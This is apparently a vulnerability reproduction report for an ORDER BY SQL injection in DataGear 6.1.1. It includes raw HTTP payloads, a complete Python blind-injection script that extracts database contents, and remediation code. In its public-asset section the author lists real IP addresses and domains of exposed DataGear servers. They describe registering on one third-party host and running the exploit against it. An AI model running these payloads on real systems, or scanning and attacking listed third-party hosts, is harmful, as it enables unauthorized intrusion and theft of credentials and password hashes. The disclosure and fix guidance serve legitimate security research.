# DataGear 6.1.1 Paging Query Endpoint ORDER BY SQL Injection Vulnerability Reproduction

## Vulnerability Information

| Item | Content |
|------|---------|
| Vulnerability Name | DataGear Paging Query Endpoint ORDER BY SQL Injection Vulnerability |
| Affected Product | DataGear Data Visualization Analysis Platform |
| Affected Versions | DataGear 6.1.1 and earlier versions (i.e., <= 6.1.1) |
| Vulnerability Type | SQL Injection (CWE-89) |
| Trigger Endpoints | `POST /user/pagingQueryData` and three other endpoints (all paging endpoints referencing `common.queryOrder` are affected) |
| Exploitation Conditions | Requires a logged-in session; any logged-in user can access these endpoints. The default configuration `disableRegister=false` allows self-registration |
| Severity | High |
| Reproduction Environment | DataGear 6.1.1, default port `50401`, embedded Derby database |

---

## 1. Vulnerability Overview

DataGear's paging query endpoints receive JSON sorting parameters from the frontend via `@RequestBody PagingQuery`. The `orders[].name` field has no whitelist or format validation; it is directly passed to `MbSqlDialect.setQueryOrderParam()`, which calls `quote()` and writes the result into the MyBatis parameter `queryOrder`. Finally, it is concatenated verbatim into the SQL statement at `ORDER BY ${queryOrder}` in `commonSqls.xml`.

`MbSqlDialect.quote()` simply wraps the identifier with the database's identifier quote character (`"` for Derby/PostgreSQL, etc., backtick `` ` `` for MySQL) and **does not escape embedded quote characters**. An attacker can therefore close the identifier in `orders[].name` and inject arbitrary SQL expressions, enabling error-based differential testing and boolean blind injection to read data such as the user table and password hashes from the DataGear metadata database.

---

## 2. Affected Scope

- DataGear 6.1.1 and earlier versions (i.e., <= 6.1.1)
- All endpoints using the `common.queryOrder` paging sort fragment, such as:
  - `POST /user/pagingQueryData`
  - `POST /analysisProject/pagingQueryData`
  - `POST /dataSet/pagingQueryData`
  - `POST /chart/pagingQueryData`
  - Other admin-side paging endpoints for users, roles, authorizations, dashboards, etc.

The first endpoint above always works, while the last three require that the system already has data in the corresponding analysis project, dataset, and chart modules.

## 3. Local Reproduction Environment

### 3.1 Environment Information

- DataGear 6.1.1
- Default port: `50401`
- Default administrator account: `admin / admin`
- Default metadata database: embedded Derby (identifier quote character is double quote `"`)

### 3.2 Startup and Configuration

1. Build and start DataGear 6.1.1 (for local debugging, you can start the `datagear-webapp` module directly in the IDE).
2. To facilitate automated script login, you can temporarily disable login verification in `config/application.properties`

3. Access in a browser:

```text
http://127.0.0.1:50401/
```

![image-20261217154855093](assets/image-20261217154855093.png)

As shown in the screenshot above, the locally deployed version is the latest version 6.1.1.

### 3.3 Logging In to Obtain a Session

After logging in with `admin/admin`, simply log in through the browser and copy `JSESSIONID` from the developer tools.

After a successful login, the response sets the Cookie:

```text
Set-Cookie: JSESSIONID=<session ID after login>; Path=/; HttpOnly
```

All subsequent reproduction requests carry this `JSESSIONID`.

---

## 4. Vulnerability Reproduction Steps

### Step 1: Baseline Request (Normal Sorting)

Request packet:

```http
POST /user/pagingQueryData HTTP/1.1
Host: 127.0.0.1:50401
Accept: application/json
Accept-Language: zh-CN
Content-Type: application/json;charset=UTF-8
Cookie: JSESSIONID=<session ID after login>
Content-Length: 64
Connection: close

{"page":1,"pageSize":10,"orders":[{"name":"name","type":"ASC"}]}
```

Expected result: HTTP `200`, returning JSON user paging data (including fields such as `items` and `total`).

Corresponding curl:

```bash
curl -i -X POST "http://127.0.0.1:50401/user/pagingQueryData" \
  -H "Content-Type: application/json" \
  -b "JSESSIONID=<session ID after login>" \
  -d '{"page":1,"pageSize":10,"orders":[{"name":"name","type":"ASC"}]}'
```

---

### Step 2: Quote Breakout, Verifying SQL Syntax Error

Change `orders[].name` to `name"` to close the identifier wrapped by `quote()`, causing an unclosed quote in the SQL statement.

Request packet:

```http
POST /user/pagingQueryData HTTP/1.1
Host: 127.0.0.1:50401
Accept: application/json
Accept-Language: zh-CN
Content-Type: application/json;charset=UTF-8
Cookie: JSESSIONID=<session ID after login>
Content-Length: 66
Connection: close

{"page":1,"pageSize":10,"orders":[{"name":"name\"","type":"ASC"}]}
```

Expected result: HTTP `500`; the server throws an SQL syntax error (such as Derby's `SQLSyntaxErrorException`, indicating an unclosed identifier/syntax error), showing that `name` is concatenated directly into the SQL without escaping.

---

### Step 3: Boolean/Error-Based Blind Injection Differential (Derby)

After closing the identifier, append a second `ORDER BY` expression and use `CASE WHEN` to control whether `CAST("name" AS INT)` is executed:

- When the condition is true, `CAST("name" AS INT)` is executed at runtime; since the `name` column value is `admin`, a type conversion exception is triggered and HTTP `400` (`DataIntegrityViolationException`) is returned.
- When the condition is false, execution goes to `ELSE 1`, no conversion is performed, and HTTP `200` is returned normally.

#### Condition True (1=1)

```http
POST /user/pagingQueryData HTTP/1.1
Host: 127.0.0.1:50401
Accept: application/json
Accept-Language: zh-CN
Content-Type: application/json;charset=UTF-8
Cookie: JSESSIONID=<session ID after login>
Content-Length: 129
Connection: close

{"page":1,"pageSize":10,"orders":[{"name":"name\" ASC, CASE WHEN (1=1) THEN CAST(\"name\" AS INT) ELSE 1 END -- ","type":"ASC"}]}
```

Expected result: HTTP `400`; the response contains `DataIntegrityViolationException` (data conversion failure).

![image-20261217155649378](assets/image-20261217155649378.png)

#### Condition False (1=2)

```http
POST /user/pagingQueryData HTTP/1.1
Host: 127.0.0.1:50401
Accept: application/json
Accept-Language: zh-CN
Content-Type: application/json;charset=UTF-8
Cookie: JSESSIONID=<session ID after login>
Content-Length: 129
Connection: close

{"page":1,"pageSize":10,"orders":[{"name":"name\" ASC, CASE WHEN (1=2) THEN CAST(\"name\" AS INT) ELSE 1 END -- ","type":"ASC"}]}
```

Expected result: HTTP `200`, returning the user list normally.

![image-20261217155703559](assets/image-20261217155703559.png)



---

### Step 5: PoC (Boolean Blind Injection to Extract Database Information)

Use `CASE WHEN (condition) THEN CAST("name" AS INT) ELSE 1 END` as a boolean oracle and extract database metadata character by character via binary search blind injection.

Local PoC script: `D:\argus_work\repos\try.py`

Example command:

```bash
python try.py --url http://127.0.0.1:50401 --session 9905AC026A7E498D259487047DE10B7A  --dbinfo     
```

Example actual output:

![image-20261217160020214](assets/image-20261217160020214.png)

```text
[*] probe Derby: True
[+] DB_TYPE = Derby
[*] extracting version ...
[+] DB_VERSION = 6.1.1
```

`6.1.1` comes from the `DATAGEAR_VERSION` table in the DataGear metadata database:

```sql
SELECT MAX(VERSION_VALUE) FROM DATAGEAR_VERSION
```

The same injection point could also be used to read the `DATAGEAR_USER` table via boolean blind injection, for example the `USER_ID`, `USER_NAME`, and `USER_PASSWORD` (password hash) of the `admin` user.

```python


# DataGear queryOrder SQL injection PoC (Order.name -> ORDER BY ${queryOrder})
# Usage:
#   python poc_queryorder_sqli.py --url http://127.0.0.1:50401 --user admin --password admin
# Log in first, send the baseline request, then perform the quote-breakout error differential and the boolean differential.

import argparse
import json
import sys

import requests


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", default="http://127.0.0.1:50401")
    ap.add_argument("--user", default="admin")
    ap.add_argument("--password", default="admin")
    ap.add_argument("--session", default="153EAD4CEFBD625D1546805A23CACB73",
                    help="JSESSIONID from an already logged-in browser; pass an empty string to log in with username/password")
    ap.add_argument("--endpoint", default="/user/pagingQueryData")
    ap.add_argument("--quote", default='"',
                    help='DB identifier quote character: use " for Derby/PostgreSQL/Oracle/SQLServer, ` for MySQL')
    ap.add_argument("--dbinfo", action="store_true", help="Use blind injection to identify the database type and extract the version")
    ap.add_argument("--verify", action="store_true", help="Verify TLS certificate")
    args = ap.parse_args()

    s = requests.Session()
    base = args.url.rstrip("/")

    # 1) Session: prefer JSESSIONID; otherwise log in
    if args.session:
        s.cookies.set("JSESSIONID", args.session)
        print("[*] using JSESSIONID:", args.session)
    else:
        r = s.post(base + "/login/doLogin",
                    data={"name": args.user, "password": args.password},
                    allow_redirects=False, timeout=10, verify=args.verify)
        print("[*] login:", r.status_code, "Location=", r.headers.get("Location"))
        if r.status_code not in (302, 303):
            print("[-] Login failed:", r.status_code, r.text[:300])
            sys.exit(1)

    def query(order_name, page=1, page_size=10):
        body = {
            "page": page,
            "pageSize": page_size,
            "orders": [{"name": order_name, "type": "ASC"}]
        }
        # Print the payload actually sent, for comparison
        print("[>] orders.name =", json.dumps(order_name, ensure_ascii=False))
        return s.post(base + args.endpoint, json=body, timeout=15,
                    allow_redirects=False, verify=args.verify)

    # 2) Baseline: normal column name must return 200 with a JSON list (prevents an expired session from being redirected to the login page)
    r = query("name")
    print("[*] baseline:", r.status_code, r.text[:200])
    ctype = r.headers.get("Content-Type", "").lower()
    if r.status_code != 200 or "json" not in ctype:
        print("[-] Baseline failed: if it is a 302/login page HTML, JSESSIONID has expired; "
            "otherwise check the endpoint path/permissions")
        sys.exit(1)

    q = args.quote

    # 3) Quote breakout -> unclosed identifier, SQL syntax error (proves name is concatenated into SQL verbatim)
    #    Generates SQL: ORDER BY "name"" ASC
    bad = "name" + q
    r = query(bad)
    print("[*] quote-breakout:", r.status_code, r.text[:200])

    # 4) Boolean/error differential: after closing the quote, append a second sort key.
    #    Derby constant-folds constant expressions at compile time (CAST('abc' AS INT) errors regardless of whether the condition is true or false),
    #    so use the column value "name" (value admin) for runtime conversion instead:
    #    Condition true -> runtime CAST("name" AS INT) throws a data conversion exception (400)
    #    Condition false -> goes to ELSE 1, skips conversion, returns normally (200)
    if q == '"':
        cast_expr = f'CAST({q}name{q} AS INT)'      # Derby / SQL Server style
    else:
        cast_expr = f'CAST({q}name{q} AS SIGNED)'   # MySQL style

    # Generates SQL (Derby):
    #   ORDER BY "name" ASC, CASE WHEN (1=1) THEN CAST("name" AS INT) ELSE 1 END -- " ASC
    p_true = f"name{q} ASC, CASE WHEN (1=1) THEN {cast_expr} ELSE 1 END -- "
    p_false = f"name{q} ASC, CASE WHEN (1=2) THEN {cast_expr} ELSE 1 END -- "

    rt = query(p_true)
    rf = query(p_false)
    print("[*] TRUE  payload:", rt.status_code, rt.text[:150])
    print("[*] FALSE payload:", rf.status_code, rf.text[:150])

    if rt.status_code != 200 and rf.status_code == 200:
        print("[+] Injection confirmed: TRUE=error / FALSE=200 (condition-controlled SQL expression execution)")
    else:
        print("[?] Expected differential not observed: check whether JSESSIONID has expired, the DB dialect, and whether the quote character is correct")

    # 5) Database fingerprint (optional): with --dbinfo, use the boolean/error differential to identify the database type and extract the version
    if args.dbinfo:
        def sql_lit(text):
            return "'" + text.replace("'", "''") + "'"

        def oracle(cond_sql):
            """Condition true -> runtime CAST("name" AS INT) returns 400; condition false -> 200."""
            payload = (f"CASE WHEN ({cond_sql}) "
                       f"THEN CAST({q}name{q} AS INT) ELSE 1 END -- ")
            payload = f"name{q} ASC, {payload}"
            r = s.post(base + args.endpoint,
                       json={"page": 1, "pageSize": 10,
                             "orders": [{"name": payload, "type": "ASC"}]},
                       timeout=15, allow_redirects=False, verify=args.verify)
            if r.status_code == 400 and "DataIntegrityViolationException" in r.text:
                return True
            if r.status_code == 200:
                return False
            raise RuntimeError(f"oracle error: HTTP {r.status_code} {r.text[:200]}")

        def oracle_safe(cond_sql):
            """Returns None when the probe expression is not applicable to the current database (table/function does not exist)."""
            try:
                return oracle(cond_sql)
            except RuntimeError:
                return None

        def extract_length(expr):
            lo, hi = 0, 512
            while lo < hi:
                mid = (lo + hi) // 2
                if oracle(f"LENGTH(({expr})) <= {mid}"):
                    hi = mid
                else:
                    lo = mid + 1
            return lo

        def extract_expr(expr):
            n = extract_length(expr)
            out = []
            for pos in range(1, n + 1):
                lo, hi = 32, 126
                while lo < hi:
                    mid = (lo + hi) // 2
                    cond = f"SUBSTR(({expr}), {pos}, 1) <= {sql_lit(chr(mid))}"
                    if oracle(cond):
                        hi = mid
                    else:
                        lo = mid + 1
                out.append(chr(lo))
                print(f"\r[*] {''.join(out)}", end="", flush=True)
            print()
            return "".join(out)

        # Catalog probe conditions and version query expressions for each database
        DB_PROBES = [
            ("Derby",      "(SELECT COUNT(*) FROM SYS.SYSTABLES) > 0",
                           "SELECT MAX(VERSION_VALUE) FROM DATAGEAR_VERSION"),
            ("MySQL",      "(SELECT COUNT(*) FROM information_schema.tables) > 0",
                           "SELECT @@version"),
            ("PostgreSQL", "(SELECT COUNT(*) FROM pg_catalog.pg_class) > 0",
                           "SELECT version()"),
            ("Oracle",     "(SELECT COUNT(*) FROM all_tables) > 0",
                           "SELECT banner FROM v$version WHERE ROWNUM = 1"),
            ("SQL Server", "(SELECT COUNT(*) FROM sys.tables) > 0",
                           "SELECT @@version"),
        ]

        print("[*] detecting database type ...")
        db_name, version_expr = None, None
        for name, probe, vexpr in DB_PROBES:
            res = oracle_safe(probe)
            print(f"[*] probe {name}: {res}")
            if res is True:
                db_name, version_expr = name, vexpr
                break

        if db_name is None:
            print("[-] Failed to identify database type")
            sys.exit(1)

        print(f"[+] DB_TYPE = {db_name}")
        print("[*] extracting version ...")
        try:
            version = extract_expr(version_expr)
            print(f"[+] DB_VERSION = {version}")
        except RuntimeError as e:
            print("[-]", e)
            sys.exit(1)


if __name__ == "__main__":
    main()
```

---

## 5. Public Internet Asset Testing

DataGear has many assets on the internet. After an initial search, I found 347 matching results (158 unique IPs).

Here are just a few examples:

```
http://47.98.241.233:50401/
58.34.38.28:8087
123.179.0.130:10001
https://datagear.dreamplusgames.com
datagear.dreamplusgames.com
cdn.yunsw.cn
https://59.110.91.152
222.87.218.87:9999
120.26.109.171
47.103.6.105
47.98.241.233:50401
106.13.92.162:50100
https://report.carealliance.com.cn
https://221.236.31.25
101.42.30.151:8080
39.107.75.145
118.24.71.140:8111
```

Here we take http://47.98.241.233:50401/ as an example. After opening it, because exploiting this vulnerability requires logging in to obtain a JSESSIONID, but the site has a registration function, we directly registered an account: try/123456

Then copy the obtained jsessionid
![image-20261217161236134](assets/image-20261217161236134.png)Then execute the PoC script file with the following command:

```
python try.py --url http://47.98.241.233:50401/ --session C7503E0E3839A765523BE1E32AAEADCE  --dbinfo     
```

![image-20261217161446435](assets/image-20261217161446435.png)

## 6. Impact

- Any logged-in user (including ordinary users who self-register under the default configuration) can inject arbitrary SQL expressions via the `orders[].name` parameter of the paging query endpoints.
- Boolean/error-based blind injection can read sensitive data from the DataGear metadata database, including user tables, role tables, permission configurations, and password hashes.
- If the database account used by the injection point has higher privileges, this can further lead to data tampering, sensitive file reading, or other database-level harm.
- The impact covers all paging endpoints that reuse `common.queryOrder`, not just `/user/pagingQueryData`.

---

## 7. Remediation Recommendations

1. **Fix the escaping logic in `MbSqlDialect.quote()`**  
   Double-escape the quote characters embedded in identifiers, for example by following the existing `JdbcUtil.quote()` approach:

```java
public String quote(String identifier)
{
    if (identifier == null)
        return null;

    String iq = getIdentifierQuote();
    // Escape the quote character inside the identifier by doubling it
    String escaped = identifier.replace(iq, iq + iq);
    return iq + escaped + iq;
}
```

2. **Apply whitelist validation to `Order.name`**  
   Validate the sort field name in `setQueryOrderParam()` or at the Controller entry point, allowing only valid column-name formats:

```java
private static final Pattern ORDER_NAME_PATTERN =
        Pattern.compile("^[A-Za-z_][A-Za-z0-9_.]*$");
```

Directly reject an `order.getName()` that does not match the format (throw an exception or ignore that sort field).

3. **More fundamental protection**  
   Sort fields cannot be precompiled with `#{}` like ordinary values. The server should maintain a whitelist mapping of sortable fields allowed by the endpoint (for example, the request passes a field identifier and the server maps it to the real column name), instead of directly concatenating user-supplied strings into `ORDER BY`.

